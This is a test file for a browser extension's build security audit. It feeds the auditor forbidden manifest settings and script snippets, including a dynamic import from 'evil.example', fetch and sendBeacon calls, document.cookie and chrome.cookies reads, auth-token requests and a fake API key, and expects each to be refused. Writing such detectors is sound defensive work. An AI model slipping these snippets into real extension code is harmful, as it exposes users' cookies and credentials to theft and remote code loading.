import { describe, expect, it } from 'vitest';
import { createManifest } from '@/manifest/manifest';
import { auditBuild } from '../../scripts/audit-rules';

const VERSION = '1.2.3';
const html =
  '<!doctype html><html><head><script type="module" src="./assets/sidepanel-a.js"></script></head></html>';

function build(changes: Record<string, string | null> = {}): Map<string, string> {
  const files = new Map<string, string>([
    ['manifest.json', JSON.stringify(createManifest(VERSION))],
    ['sidepanel.html', html],
    ['background.js', 'chrome.runtime.onMessage.addListener(f);chrome.tabs?.query({})'],
    ['studio.js', 'chrome.runtime.onMessage.addListener(f);f(location.href)'],
    ['assets/sidepanel-a.js', 'chrome.runtime.sendMessage({});x="https://react.dev/errors/"'],
    ['assets/sidepanel-a.css', 'a{color:red}'],
    ...[16, 32, 48, 128].map((s): [string, string] => [`icons/icon-${s}.png`, '']),
  ]);
  for (const [path, text] of Object.entries(changes)) {
    if (text === null) files.delete(path);
    else files.set(path, text);
  }
  return files;
}

function manifestWith(change: Record<string, unknown>): string {
  return JSON.stringify({ ...createManifest(VERSION), ...change });
}

describe('security audit of the build', () => {
  it('accepts exactly what was approved', () => {
    expect(auditBuild(build(), VERSION)).toEqual([]);
  });

  it.each([
    ['extra permission', manifestWith({ permissions: ['sidePanel', 'tabs'] })],
    ['wider host', manifestWith({ host_permissions: ['https://*.youtube.com/*'] })],
    ['optional permission', manifestWith({ optional_permissions: ['cookies'] })],
    ['web page access', manifestWith({ externally_connectable: { matches: ['<all_urls>'] } })],
    ['exposed files', manifestWith({ web_accessible_resources: [] })],
    ['weaker CSP', manifestWith({ content_security_policy: { extension_pages: 'script-src *' } })],
    ['older manifest', manifestWith({ manifest_version: 2 })],
    ['wrong version', manifestWith({ version: '9.9.9' })],
    ['all frames', manifestWith({ content_scripts: [{ all_frames: true }] })],
    ['not JSON', '{'],
  ])('refuses a manifest with: %s', (_name, text) => {
    expect(auditBuild(build({ 'manifest.json': text }), VERSION)).not.toEqual([]);
  });

  it.each([
    'eval("1")',
    'new Function("1")',
    'fetch("https://studio.youtube.com/x")',
    'globalThis.fetch(u)',
    'new XMLHttpRequest',
    'new WebSocket(u)',
    'navigator.sendBeacon(u)',
    'importScripts("x.js")',
    'import("https://evil.example/x.js")',
    'document.cookie',
    'cookieStore.get("a")',
    'navigator.credentials.get()',
    'chrome["cookies"]',
    'chrome.cookies.getAll({})',
    'chrome.scripting.executeScript({})',
    'chrome.debugger.attach({})',
    'chrome.identity.getAuthToken({})',
    'chrome.permissions.request({})',
    'chrome?.webRequest?.onBeforeRequest',
    'x="https://evil.example/"',
    `x="AIza${'a'.repeat(35)}"`,
    'x="/youtubei/v1/captions"',
    '//# sourceMappingURL=x.map',
  ])('refuses a script containing: %s', (code) => {
    for (const path of ['background.js', 'assets/sidepanel-a.js', 'studio.js']) {
      const problems = auditBuild(build({ [path]: code }), VERSION);
      expect(
        problems.filter((p) => p.startsWith(path)),
        path,
      ).not.toEqual([]);
    }
  });

  it.each([
    'document.querySelector("a")',
    'el.click()',
    'localStorage.x',
    'window.ytcfg',
    'history.pushState({},"")',
    'location.assign("/")',
    'x'.repeat(5_000),
  ])('refuses a content script that does more than answer: %s', (code) => {
    expect(auditBuild(build({ 'studio.js': code }), VERSION)).not.toEqual([]);
  });

  it.each([
    '<script>1</script>',
    '<style>a{}</style>',
    '<body onload="x()">',
    '<iframe src="x"></iframe>',
    '<script src="https://cdn.example/x.js"></script>',
    '<link href="//cdn.example/x.css">',
  ])('refuses a page containing: %s', (extra) => {
    expect(auditBuild(build({ 'sidepanel.html': html + extra }), VERSION)).not.toEqual([]);
  });

  it('refuses missing and unexpected files', () => {
    expect(auditBuild(build({ 'studio.js': null }), VERSION)).toContain('missing file: studio.js');
    expect(auditBuild(build({ 'icons/icon-48.png': null }), VERSION)).not.toEqual([]);
    for (const path of ['assets/sidepanel-a.js.map', '.env', 'key.pem', 'other.js']) {
      expect(auditBuild(build({ [path]: '' }), VERSION)).toContain(`unexpected file: ${path}`);
    }
    expect(auditBuild(build({ 'assets/sidepanel-a.css': '@import "x"' }), VERSION)).not.toEqual([]);
  });
});
